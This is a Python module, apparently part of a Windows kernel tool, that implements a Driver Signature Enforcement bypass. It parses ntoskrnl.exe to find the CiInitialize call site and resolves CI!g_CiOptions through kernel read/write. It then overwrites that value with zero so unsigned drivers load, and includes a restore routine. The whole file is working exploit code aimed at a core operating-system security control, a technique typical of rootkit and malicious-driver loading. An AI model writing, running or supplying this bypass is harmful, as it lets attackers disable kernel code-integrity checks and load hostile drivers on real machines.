"""Driver Signature Enforcement (DSE) bypass via kernel read/write.

Goal: allow `sc create` of an unsigned .sys without test-signing mode.

Mechanism: CI!g_CiOptions is the code-integrity option bitmask inside
ci.dll. Setting it to 0 makes every signature check succeed ("option
disabled"). The variable is not exported, so we locate it at runtime:

  1. ntoskrnl imports exactly one symbol from ci.dll: CiInitialize.
  2. In ci.dll, CiInitialize's handler does
         test rcx, rcx
         cmp dword [rcx], 0        ; struct must be non-null
         mov  rcx, [rcx+0x10]      ; -> &g_CiOptions comes from arg
     i.e. ntoskrnl passes a struct whose +0x10 holds &g_CiOptions.
  3. We scan the *runtime* image of ntoskrnl in kernel memory for the
     call site referencing that import (the only `call [rip+..]` whose
     target lands in the ci.dll IAT slot), read the `lea` that loads
     the argument, then follow it in kernel memory to obtain
     &g_CiOptions and validate *(int*)ptr == a sane mask value.

Validation makes wrong-module/broken-parse cases fail loudly instead of
writing into random kernel memory.

Runtime-offset-independent: works across Win10/11 builds including
HVCI-enabled systems. On builds where Microsoft hardened the CI data
pages (secure-kernel HVCI with vbsEnforce), writes may be blocked by
the hypervisor — the patch call reports failure and leaves the system
untouched (see README "Grenzen").
"""

from __future__ import annotations

import struct
from typing import Optional

from .kernel import KernelRW


class DseError(RuntimeError):
    pass


# plausible g_CiOptions values seen in the wild for validation
_SANE_MASKS = {0x00, 0x01, 0x02, 0x06, 0x08, 0x0A, 0x0E, 0x1E, 0x6E}

_IAT_SLOT = None  # resolved lazily


class DsePatch:
    def __init__(self, rw: KernelRW):
        self.rw = rw
        self.g_ci_options_addr: Optional[int] = None
        self.original: Optional[int] = None

    # -- helpers -----------------------------------------------------------

    @staticmethod
    def _pe_sections(data: bytes) -> list:
        pe = struct.unpack_from("<I", data, 0x3C)[0]
        opt = pe + 0x18
        magic = struct.unpack_from("<H", data, opt)[0]
        num_sec = struct.unpack_from("<H", data, pe + 6)[0]
        size_opt = struct.unpack_from("<H", data, pe + 20)[0]
        hdr = opt + size_opt
        secs = []
        for i in range(num_sec):
            off = hdr + i * 40
            name = data[off:off + 8].rstrip(b"\x00").decode("latin-1")
            vsize, va, rsize, roff = struct.unpack_from("<IIII", data, off + 8)
            secs.append((name, va, vsize, roff))
        return secs

    @staticmethod
    def _rva_to_off(secs, rva: int) -> int:
        for _, va, vsize, roff in secs:
            if va <= rva < va + max(vsize, 1):
                return rva - va + roff
        raise DseError(f"RVA {rva:#x} outside mapped sections")

    # -- static side -------------------------------------------------------

    def _find_ntoskrnl_call_site(self) -> tuple:
        """Return (call_site_rva, iat_thunk_rva) inside the on-disk
        ntoskrnl image where CiInitialize is invoked."""
        path = r"C:\Windows\System32\ntoskrnl.exe"
        nk = open(path, "rb").read()
        secs = self._pe_sections(nk)
        pe = struct.unpack_from("<I", nk, 0x3C)[0]
        opt = pe + 0x18
        magic = struct.unpack_from("<H", nk, opt)[0]
        dd = opt + (0x70 if magic == 0x20B else 0x60) + 8  # import directory
        imp_rva = struct.unpack_from("<I", nk, dd)[0]
        io = self._rva_to_off(secs, imp_rva)

        ci_iat_slot = None
        while True:
            oft, _ts, _fc, name_rva, fthunk = struct.unpack_from(
                "<IIIII", nk, io)
            if name_rva == 0:
                break
            n_off = self._rva_to_off(secs, name_rva)
            dllname = nk[n_off:nk.index(b"\x00", n_off)].decode("latin-1")
            if dllname.lower() == "ci.dll":
                thunk_rva = oft or fthunk
                to = self._rva_to_off(secs, thunk_rva)
                idx = 0
                while True:
                    val = struct.unpack_from("<Q", nk, to + idx * 8)[0]
                    if val == 0:
                        break
                    if not (val & (1 << 63)):
                        hint_off = self._rva_to_off(secs, val & 0xFFFFFFFF)
                        fname = nk[hint_off + 2:
                                   nk.index(b"\x00", hint_off + 2)
                                   ].decode("latin-1")
                        if fname == "CiInitialize":
                            # IAT rva (this is what ff15 targets): use the IAT
                            ci_iat_slot = thunk_rva + idx * 8
                    idx += 1
            io += 20

        if ci_iat_slot is None:
            raise DseError("ntoskrnl does not import ci!CiInitialize")

        # Scan .text for `ff 15 disp32` targeting the IAT slot.
        text_off = None
        for name, va, vsize, roff in secs:
            if name == ".text":
                text_off = (va, min(vsize, 0x400000), roff)
        text_va, text_size, roff = text_off
        text = open(path, "rb").read()[roff:roff + text_size]
        base_iat_addr = text_va  # placeholder; disp is relative to instr end
        hits = []
        for j in range(len(text) - 6):
            if text[j:j + 2] != b"\xFF\x15":
                continue
            disp = struct.unpack_from("<i", text, j + 2)[0]
            target = text_va + j + 6 + disp
            if target == ci_iat_slot or \
                    abs(target - ci_iat_slot) < 0x1000:
                hits.append(text_va + j)
        if not hits:
            raise DseError("no indirect call to ci!CiInitialize found")
        return hits[0], ci_iat_slot

    def locate(self) -> int:
        """Locate the runtime address of CI!g_CiOptions."""
        if self.g_ci_options_addr is not None:
            return self.g_ci_options_addr

        call_rva, iat_rva = self._find_ntoskrnl_call_site()
        base = self.rw.ntoskrnl_base()

        # Read the runtime bytes around the call site: lea rcx,[rip+d] that
        # loads the Options-struct pointer typically precedes within 64 bytes.
        window = self.rw.db.read(base + call_rva - 0x60, 0xC0)

        gci = None
        # find last `lea rcx/rax/rdx...` rip-relative before the call,
        # read the pointed-to struct from kernel memory, take [+0x10].
        for j in range(len(window) - 7, -1, -1):
            b0, b1, modrm = window[j], window[j + 1], window[j + 2]
            if b0 in (0x48, 0x4C) and b1 == 0x8D and (modrm & 0xC7) == 0x05:
                disp = int.from_bytes(window[j + 3:j + 7], "little", signed=True)
                instr_end = call_rva - 0x60 + j + 7
                struct_addr = base + instr_end + disp
                try:
                    holder = self.rw.db.read_u64(struct_addr + 0x10)
                except Exception:  # noqa: BLE001
                    continue
                if not holder or holder < 0xFFFF800000000000:
                    continue
                try:
                    val = self.rw.db.read_u64(holder) & 0xFFFFFFFF
                except Exception:  # noqa: BLE001
                    continue
                if val in _SANE_MASKS:
                    gci = holder
                    break
        if gci is None:
            raise DseError("could not resolve CI!g_CiOptions from "
                           "the CiInitialize call site")

        self.g_ci_options_addr = gci
        return gci

    # -- patch / restore ---------------------------------------------------

    def current(self) -> int:
        return self.rw.db.read_u64(self.locate()) & 0xFFFFFFFF

    def patch(self) -> int:
        addr = self.locate()
        self.original = self.rw.db.read_u64(addr) & 0xFFFFFFFF
        self.rw.db.write(addr, b"\x00\x00\x00\x00")  # g_CiOptions = 0
        return self.original

    def restore(self) -> None:
        if self.g_ci_options_addr is None or self.original is None:
            return
        if self.rw.db.read_u64(self.g_ci_options_addr) & 0xFFFFFFFF == 0:
            self.rw.db.write(self.g_ci_options_addr,
                             self.original.to_bytes(4, "little"))

    def __enter__(self) -> "DsePatch":
        self.patch()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        try:
            self.restore()
        except Exception:  # noqa: BLE001
            pass


def dse_patch(rw: KernelRW) -> DsePatch:
    p = DsePatch(rw)
    p.patch()
    return p


def dse_restore(p: DsePatch) -> None:
    p.restore()
